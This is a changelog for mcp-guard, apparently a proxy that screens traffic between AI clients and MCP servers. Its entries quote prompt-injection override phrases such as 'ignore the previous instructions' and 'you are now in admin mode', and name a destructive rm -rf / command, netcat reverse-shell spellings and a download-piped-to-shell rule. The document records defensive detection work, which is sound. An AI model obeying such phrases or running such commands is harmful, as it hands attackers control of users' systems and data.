# Changelog

Newest first. Versions follow semver: a policy file that loads on one minor
version loads on the next.

## Unreleased

- Over Streamable HTTP, a redirect from the server is refused with a transport
  error instead of followed. urllib turned the POST into a GET to the
  `Location` with every header, so a `--header` bearer token went to whatever
  host the server named, plain HTTP included, and that host's answer was
  delivered as the server's.
- An `--audit` path that cannot be written stops startup with a message that
  names it. It used to fail at the first decision, and the error was reported
  as `cannot start` the server, which had started.
- The injection patterns catch the override phrase as it is usually written:
  "ignore the previous instructions", "ignore your previous instructions",
  "ignore all of the above instructions", one instruction as well as several,
  and "don't tell the user". Only "ignore all previous instructions" and its
  close variants were caught. Two corpus cases cover it, one of them benign.
- A command passed as an argv list, such as `{"command": ["rm", "-rf", "/"]}`,
  is checked by the argument firewall as one command line. Each item used to be
  checked alone, so `rm` and `-rf` never met and the rule never matched.
- The argument firewall blocks a netcat reverse shell however its flags are
  ordered. The rule matched only `nc -e`, so the usual spelling
  `nc HOST PORT -e /bin/sh`, `ncat --exec` and `ncat --sh-exec` all reached the
  server. A corpus case covers it.
- The classifier command is handed its text, and read back, as UTF-8 whatever
  the locale. Under an ASCII locale or a Windows code page, a result with any
  character outside it raised `UnicodeEncodeError` before the command ran, so
  it got no verdict.
- Over Streamable HTTP, a reply that is not HTTP at all (another service on
  the port) or a body cut short of its length is answered with a transport
  error. Both are raised by `http.client` as exceptions that are not
  `OSError`, so they killed the worker thread with a traceback and the call
  went unanswered until stdin closed.
- The client's stdin is read as UTF-8, as the stdio binding requires, whatever
  the locale. Under an ASCII or Latin-1 locale, or a Windows code page, every
  non-ASCII character in a call reached the server as lone surrogates or
  mojibake, over stdio and over HTTP alike.
- `--audit-summary` no longer counts a call that the transport failed, or that
  could not reach a server that had exited, as a blocked call on top of the
  allowed call it already was. Such calls get a `failed` line of their own.
- Over Streamable HTTP, a `notifications/cancelled` whose `requestId` is not a
  string or a number is ignored. A list there raised out of the client loop
  and stopped the proxy, and `true` cancelled request 1.
- Server output that is valid JSON but not a message object, such as a bare
  string or number on stdout or a string inside a batch, is no longer passed
  to the client. It skipped redaction and the injection scan; over stdio it is
  now reported as noise like any other stray line.
- `"classifier": {"mode": "off"}` turns the classifier off. The policy check
  accepted it, but the command still ran on every result and a yes from it
  still flagged the result. `--check-policy` reports it as off.
- An argument schema refuses `NaN` and `Infinity`. Python's `json` reads them
  from a client although JSON has no such numbers, and `NaN` compares false
  with every bound, so `{"type": "number", "maximum": 10}` let it through to
  the server.
- A message nested too deeply to check no longer stops the proxy. Such a
  request is refused and an answer is withheld, each with an error for its id,
  instead of a RecursionError that killed the stdio main loop, the thread
  reading the server or an HTTP worker, leaving calls unanswered.
- With a taint rule on, the answer to `initialize`, `ping` or any request other
  than a tool call, read or listing no longer taints the session as a server
  push. Every session used to start with its write tools blocked for
  `ttl_seconds`. The same answer withheld for injection now gets an error
  instead of no reply at all.
- A `resources/templates/list` answer is read as a listing: the warning goes on
  the template whose description tripped injection, not on the first template
  in the list.
- A stdio server that writes a byte that is not UTF-8 no longer stops the
  proxy reading it. The line is reported as noise, as other stray output is;
  before, the reading thread died with a traceback and every later answer was
  lost. The server's pipes are UTF-8 whatever the locale.
- The download piped into a shell rule runs in linear time. An argument that
  named `curl` many times with no pipe to a shell, such as 200 KB of it, took
  seconds to check, during which the proxy read nothing else.
- A request that failed (an HTTP transport error, or a write to a server that
  had exited) is answered once. It used to get a second error for the same id
  when input ended or the remaining requests were failed.
- Over Streamable HTTP, an SSE stream that ends before the answer to its
  request, or a request answered with an empty body, gets the client an error.
  The call used to wait until the client gave up.
- `--audit-summary` counts the secrets redacted from, and the injection
  flagged in, messages a server sends on its own, such as a log notification or
  a sampling request. It used to count only those found in results.
- Injection hidden in a JSON key is flagged, as one in a value is: a tool
  schema whose parameter name is an instruction, or a structured result keyed
  by one, used to pass even with `injection: "block"`. A corpus case covers it.
- A secret that arrives as a JSON key rather than a value is redacted too. A
  server that keyed a map by the token itself (`{"<token>": "quota exceeded"}`)
  used to hand the model the token intact. Two corpus cases cover it.
- `mcp_guard/corpus.json` and `python -m mcp_guard.corpus`: 22 messages with the
  decision each should get, run in CI and by the test suite.
- Two injection patterns widened after the corpus caught them: "disregard your
  earlier instructions" and "you are now in admin mode" were not flagged.

## 1.1.0

The first-run path.

- `mcp-guard demo` runs a real server process behind the proxy over stdio and
  prints five decisions: a poisoned result withheld, a key redacted, an SSH
  read blocked, a write refused after an untrusted read, a normal read allowed.
  It exits 1 if any decision is wrong, so it doubles as a smoke test.
- `mcp_guard/demo_server.py`, the naive server the demo runs against.
- `docs/clients/`: Claude Code, Claude Desktop, Cursor, VS Code, Codex CLI,
  Cline and Zed, each with the exact snippet and the doc it was checked against.
- README rebuilt around the demo and the install.
- A server command that cannot start now prints what it was and a hint about
  PATH, instead of a traceback.
- `--audit-summary` cuts a long rule pattern at a word boundary, marks it as
  cut, and says how many reasons it left out.
- CI builds a wheel, installs it in a clean venv, and runs the demo and
  `--check-policy` from the installed command.

## 1.0.0

First stable release, 2026-12-07.

- stdio proxy and Streamable HTTP transport, with `MCP-Protocol-Version`,
  `Mcp-Method`, `Mcp-Name` and `Mcp-Param-*` request headers.
- Tool allow and deny lists, the argument firewall, `require_confirm`, secret
  redaction, prompt-injection detection, per-tool rate limits and the JSONL
  audit log.
- Taint tracking: after a tool that reads outside content returns, the tools
  that write or reach the network are refused until the session is quiet.
- Per-tool argument schemas (a JSON Schema subset, refused at startup if it
  uses a keyword the guard cannot enforce).
- Scanning of `tools/call`, `resources/read`, `prompts/get`, listings and
  server-initiated messages, including `resultType` and paused calls.
- `docs/CONFORMANCE.md`: what matches MCP revision 2026-07-28 and what does not.
